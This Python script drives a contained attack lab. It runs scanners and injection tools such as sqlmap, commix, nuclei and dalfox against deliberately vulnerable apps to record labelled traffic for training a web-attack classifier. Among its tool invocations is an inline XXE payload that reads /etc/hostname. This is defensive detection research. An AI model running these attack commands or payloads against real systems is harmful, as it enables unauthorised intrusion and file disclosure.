#!/usr/bin/env python3
"""Attack-lab driver: run the pinned tools in ground-truth-labelled windows.

Usage (as root, on the lab, after setup): drive.py SECONDS OUT_DIR

Every request the lab records goes through the host's nginx with the Shrike
capture module, exactly as in the benign lab, so the W10 ingest reads the
export unchanged. The label of each request is recorded OUTSIDE the request,
in `OUT_DIR/ground-truth.jsonl`: one line per run (one tool against one
target for one class), with the run's start and end as RFC 3339 UTC. The
events of a run are those the daemon received in that window (the event's
`time`, C7). Nothing about the label is ever sent to nginx or the apps, so it
cannot leak into a training feature. The runs are strictly sequential with a
one-second guard gap, so the windows never overlap.

The driver does not decide labels for the model; it records what it did. The
ground truth is:

    tool          the tool that sent the requests (pinned; manifest lab-*)
    intended_class one of the 8-class model's classes, or "benign"
    target        the application the run targeted
    host          the Host header the run used (<target>.lab.test)
    split_target  "train" or "test": held out by target application, so a
                  test application (Mutillidae II, sink-test) is never trained
                  on (training/data/README.md, this lab's README.md)
    kind          "attack" or "benign" (the baseline hard negatives)

The driver runs offline: nuclei uses the vendored templates and no OAST,
ffuf replays the vendored payload lists, and no tool may reach the internet
(the lab has no route to it; README.md "Containment").
"""

import json
import subprocess
import sys
import time
from datetime import datetime, timezone

GW = "172.31.0.1"  # the host's nginx, the recorded entry point (compose.yaml)
TOOLS = "tools"  # compose service names resolved to container ids below
ZAP = "zap"

# Target application -> (Host header, split_target). Held out by target:
# a test target is never trained on.
TARGETS = {
    "dvwa": ("dvwa.lab.test", "train"),
    "juice": ("juice.lab.test", "train"),
    "webgoat": ("webgoat.lab.test", "train"),
    "sink": ("sink.lab.test", "train"),
    "mutillidae": ("mutillidae.lab.test", "test"),
    "sink-test": ("sink-test.lab.test", "test"),
}

# Payload lists in the tools image (labs/attack/tools/Dockerfile), per class.
PATT = "/opt/payloads/patt"
FUZZDB = "/opt/payloads/fuzzdb/attack"
LISTS = {
    "sqli": f"{PATT}/SQL Injection/Intruder/Auth_Bypass.txt",
    "xss": f"{PATT}/XSS Injection/Intruders/IntrudersXSS.txt",
    "cmdi": f"{PATT}/Command Injection/Intruder/command_exec.txt",
    "traversal": f"{FUZZDB}/path-traversal/path-traversal-windows.txt",
    "ssti": f"{PATT}/Server Side Template Injection/Intruder/ssti.fuzz",
    "ldap": f"{PATT}/LDAP Injection/Intruder/LDAP_FUZZ.txt",
    "nosql": f"{PATT}/NoSQL Injection/Intruder/NoSQL.txt",
    "redirect": f"{FUZZDB}/redirect/redirect-urls-template.txt",
}
# The sink route each payload class is replayed against (sink/app.py).
SINK_ROUTE = {"sqli": "/sqli?id=FUZZ", "xss": "/xss?q=FUZZ", "cmdi": "/cmd?host=FUZZ",
              "traversal": "/path?file=FUZZ", "ssti": "/tpl?name=FUZZ",
              "ldap": "/dir?filter=FUZZ", "nosql": "/dir?user=FUZZ", "redirect": "/fetch?url=FUZZ"}


def now():
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def container(service):
    # By compose labels, so it works with docker-compose v1 (Debian, which
    # names containers lab_<service>_1) and v2 alike.
    out = subprocess.run(
        ["docker", "ps", "-q",
         "-f", "label=com.docker.compose.project=lab",
         "-f", f"label=com.docker.compose.service={service}"],
        capture_output=True, text=True).stdout.strip()
    return out.splitlines()[0] if out else ""


def host_of(target):
    return TARGETS[target][0]


class Driver:
    # Rough number of runs in plan(): used only to bound one run's share of
    # the budget, so a slow tool cannot starve the rest.
    EST_RUNS = 60

    def __init__(self, out_dir, budget_s):
        self.out = out_dir
        self.budget = budget_s
        self.deadline = time.monotonic() + budget_s
        self.cap = max(15, budget_s // self.EST_RUNS)
        self.gt = open(f"{out_dir}/ground-truth.jsonl", "w", encoding="utf-8")
        self.stats = []
        self.tools = container(TOOLS)
        self.zap = container(ZAP)

    def left(self):
        return max(0, int(self.deadline - time.monotonic()))

    def run_s(self):
        """Seconds this run may take: its share of the budget, but no more
        than the budget has left."""
        return min(self.left(), self.cap)

    def run(self, tool, intended_class, target, kind, argv, zap=False):
        """One window: record start, run argv in the tool (or zap) container, record end."""
        if self.left() <= 0:
            return
        cid = self.zap if zap else self.tools
        host, split = TARGETS[target]
        start = now()
        rc = None
        try:
            p = subprocess.run(["docker", "exec", cid, "sh", "-lc", argv],
                               capture_output=True, text=True, timeout=self.run_s() + 10)
            rc = p.returncode
        except subprocess.TimeoutExpired:
            rc = "timeout"
        end = now()
        rec = {"tool": tool, "intended_class": intended_class, "target": target,
               "host": host, "split_target": split, "kind": kind,
               "start": start, "end": end}
        self.gt.write(json.dumps(rec, sort_keys=True) + "\n")
        self.gt.flush()
        self.stats.append({**rec, "exit": rc})
        print(f"  [{split:5}] {tool:9} {intended_class:12} {target:11} {start} -> {end} (exit {rc})", flush=True)
        time.sleep(1)  # guard gap: windows never overlap

    # --- tool invocations (bounded, offline) --------------------------------

    def ffuf(self, cls, target, label_class):
        host = host_of(target)
        route = SINK_ROUTE[cls]
        argv = (f"ffuf -u 'http://{GW}{route}' -H 'Host: {host}' "
                f"-w '{LISTS[cls]}' -t 20 -rate 200 -s -timeout 5 -maxtime {self.run_s()} "
                f"-mc all -o /dev/null 2>/dev/null || true")
        self.run("ffuf", label_class, target, "attack", argv)

    def nuclei(self, templates, cls, target):
        host = host_of(target)
        argv = (f"nuclei -u 'http://{GW}/' -H 'Host: {host}' -dast -duc -ni "
                f"-t {templates} -rl 150 -timeout 5 -no-color -silent -o /dev/null "
                f"2>/dev/null || true")
        self.run("nuclei", cls, target, "attack", argv)

    def sqlmap(self, target, url):
        host = host_of(target)
        argv = (f"python3 /opt/tools/sqlmap/sqlmap.py -u '{url}' "
                f"--headers='Host: {host}' --batch --random-agent --level=2 --risk=1 "
                f"--technique=BEUST --crawl=1 --answers='quit=N,crack=N,dict=N,continue=Y' "
                f"--disable-coloring --flush-session --fresh-queries -v0 || true")
        self.run("sqlmap", "sqli", target, "attack", argv)

    def ghauri(self, target, url):
        host = host_of(target)
        argv = (f"python3 /opt/tools/ghauri/ghauri.py -u '{url}' "
                f"--headers='Host: {host}' --batch --level 2 --confirm || true")
        self.run("ghauri", "sqli", target, "attack", argv)

    def commix(self, target, url):
        host = host_of(target)
        argv = (f"python3 /opt/tools/commix/commix.py -u '{url}' "
                f"--headers='Host: {host}' --batch --random-agent --level=2 || true")
        self.run("commix", "cmdi", target, "attack", argv)

    def dalfox(self, target, url):
        host = host_of(target)
        # dalfox v3 CLI (Rust rewrite): `scan` subcommand.
        argv = (f"dalfox scan '{url}' -H 'Host: {host}' --no-color --silence "
                f"--workers 10 --timeout 5 || true")
        self.run("dalfox", "xss", target, "attack", argv)

    def xsstrike(self, target, url):
        host = host_of(target)
        argv = (f"python3 /opt/tools/xsstrike/xsstrike.py -u '{url}' "
                f"--headers 'Host: {host}' --skip --timeout 5 || true")
        self.run("xsstrike", "xss", target, "attack", argv)

    def nikto(self, target):
        host = host_of(target)
        argv = (f"nikto -h {GW} -vhost {host} -maxtime {self.run_s()}s "
                f"-nointeractive -ask no || true")
        self.run("nikto", "other_attack", target, "attack", argv)

    def zap_scan(self, target):
        if not self.zap or self.left() < 120:
            return
        host = host_of(target)
        argv = (f"/zap/zap.sh -cmd -silent -nostdout "
                f"-config connection.dnsTtlSuccessfulQueries=-1 "
                f"-quickurl http://{GW}/ -quickout /tmp/zap.json "
                f"-config replacer.full_list(0).description=host "
                f"-config replacer.full_list(0).enabled=true "
                f"-config replacer.full_list(0).matchtype=REQ_HEADER "
                f"-config replacer.full_list(0).matchstr=Host "
                f"-config replacer.full_list(0).replacement={host} || true")
        self.run("zap", "other_attack", target, "attack", argv, zap=True)

    def benign_baseline(self, target):
        """Hard negatives: ordinary, harmless requests against the same app."""
        host = host_of(target)
        argv = (f"for p in / /index.php /login /search?q=hello /about "
                f"/products?limit=10 /api/v1/info /favicon.ico /robots.txt; do "
                f"curl -s -o /dev/null -m 5 -H 'Host: {host}' "
                f"-A 'Mozilla/5.0 (X11; Linux x86_64) baseline' \"http://{GW}$p\" || true; "
                f"done; sleep 1")
        self.run("baseline", "benign", target, "benign", argv)

    def close(self):
        self.gt.close()
        with open(f"{self.out}/driver-stats.json", "w", encoding="utf-8") as f:
            json.dump({"budget_s": self.budget, "runs": self.stats,
                       "tools_image": container(TOOLS) != "", "zap": self.zap != ""}, f, indent=2)


# URLs with an obvious injection point on each real app (the request is what
# matters, not whether the app is exploitable).
SQLI_URL = {
    "dvwa": f"http://{GW}/vulnerabilities/sqli/?id=1&Submit=Submit",
    "mutillidae": f"http://{GW}/index.php?page=user-info.php&username=1&password=1&user-info-php-submit-button=View",
}
CMDI_URL = {
    "dvwa": f"http://{GW}/vulnerabilities/exec/",
    "mutillidae": f"http://{GW}/index.php?page=dns-lookup.php&target_host=127.0.0.1&dns-lookup-php-submit-button=Lookup",
}
XSS_URL = {
    "juice": f"http://{GW}/rest/products/search?q=test",
    "mutillidae": f"http://{GW}/index.php?page=add-to-your-blog.php",
}


def plan(d):
    """Sequential runs. Train targets feed attack-lab; the held-out targets
    (mutillidae, sink-test) feed attack-lab-test. Interactive tools drive the
    real apps; ffuf payload replay covers every class on the sink; nuclei and
    ffuf also hit the held-out targets, held out by target not by tool."""
    tmpl = "/opt/nuclei-templates/dast/vulnerabilities"

    # Sink payload replay: every class, train (sink) and held out (sink-test).
    for cls in ("sqli", "xss", "cmdi", "traversal", "ssti"):
        d.ffuf(cls, "sink", cls)
        d.ffuf(cls, "sink-test", cls)
    for cls in ("ldap", "nosql", "redirect"):  # fold into other_attack (spec 9.2)
        d.ffuf(cls, "sink", "other_attack")
        d.ffuf(cls, "sink-test", "other_attack")

    # XXE on the sink's /xml route (POST), train and held out.
    for t in ("sink", "sink-test"):
        host = host_of(t)
        body = "<?xml version='1.0'?><!DOCTYPE r [<!ENTITY e SYSTEM 'file:///etc/hostname'>]><r>&e;</r>"
        argv = (f"i=0; while [ $i -lt 40 ]; do curl -s -o /dev/null -m 5 -X POST "
                f"-H 'Host: {host}' -H 'Content-Type: application/xml' "
                f"--data '{body}' 'http://{GW}/xml'; i=$((i+1)); done")
        d.run("payload-xxe", "xxe", t, "attack", argv)

    # Interactive tools on the real training apps. sqlmap is NOT run against a
    # training target: its authors' reading of its licence excludes training
    # on its output, so it runs only against the held-out targets below
    # (manifest attack-lab-test, split test).
    d.ghauri("dvwa", SQLI_URL["dvwa"])
    d.commix("dvwa", CMDI_URL["dvwa"])
    d.dalfox("juice", XSS_URL["juice"])
    d.xsstrike("juice", XSS_URL["juice"])
    d.nuclei(f"{tmpl}/sqli/", "sqli", "dvwa")
    d.nuclei(f"{tmpl}/xss/", "xss", "juice")
    d.nuclei(f"{tmpl}/cmdi/", "cmdi", "dvwa")
    d.nuclei(f"{tmpl}/lfi/", "traversal", "dvwa")
    d.nuclei(f"{tmpl}/ssti/", "ssti", "webgoat")
    d.nuclei(f"{tmpl}/xxe/", "xxe", "webgoat")
    d.nikto("webgoat")

    # The held-out target (Mutillidae II): same tools, labelled test by target.
    d.sqlmap("mutillidae", SQLI_URL["mutillidae"])
    d.commix("mutillidae", CMDI_URL["mutillidae"])
    d.nuclei(f"{tmpl}/sqli/", "sqli", "mutillidae")
    d.nuclei(f"{tmpl}/xss/", "xss", "mutillidae")
    d.nuclei(f"{tmpl}/lfi/", "traversal", "mutillidae")
    d.nuclei(f"{tmpl}/ssti/", "ssti", "mutillidae")
    d.nuclei(f"{tmpl}/xxe/", "xxe", "mutillidae")
    d.nikto("mutillidae")
    d.zap_scan("mutillidae")

    # Benign baseline (hard negatives) against every target.
    for t in TARGETS:
        d.benign_baseline(t)


def main():
    if len(sys.argv) != 3:
        sys.exit("usage: drive.py SECONDS OUT_DIR")
    budget = int(sys.argv[1])
    out = sys.argv[2]
    d = Driver(out, budget)
    if not d.tools:
        sys.exit("drive: the tools container is not running")
    print(f"== drive: {budget} s budget, tools={d.tools[:12]} zap={'yes' if d.zap else 'no'}", flush=True)
    try:
        plan(d)
    finally:
        d.close()
    print("== drive: done", flush=True)


if __name__ == "__main__":
    main()
